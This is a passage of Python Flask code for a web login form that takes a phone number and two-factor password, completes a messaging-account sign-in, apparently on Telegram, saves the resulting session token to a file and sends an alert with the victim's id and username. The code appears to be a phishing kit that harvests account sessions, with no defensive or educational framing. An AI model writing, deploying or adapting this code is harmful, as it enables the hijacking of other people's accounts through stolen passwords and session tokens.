def password():
    phone = request.form.get("phone", "").strip()
    if not phone.startswith("+"):
        phone = "+" + phone
    pw = request.form.get("password", "").strip()
    p = _pending.get(phone)
    if not p:
        return render_template("login.html", step="phone", err="сессия истекла", phone="")

    c = p["client"]

    async def flow():
        try:
            await c.sign_in(password=pw)
            sess = c.session.save()
            me = await c.get_me()
            await c.disconnect()
            return {"ok": True, "session": sess, "id": me.id,
                    "username": me.username or "", "phone": phone}
        except Exception as e:
            await c.disconnect()
            return {"ok": False, "err": str(e)[:90]}

    r = asyncio.run(flow())
    if not r["ok"]:
        return render_template("login.html", step="password", err=r["err"], phone=phone)

    _pending.pop(phone, None)
    path = f"sessions/{r['id']}.session"
    with open(path, "w") as f:
        f.write(r["session"])
    notify(f"✅ сессия (2FA)\nid: {r['id']}\nusername: @{r['username']}")
    return render_template("login.html", step="done", err=None, phone="")

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080)
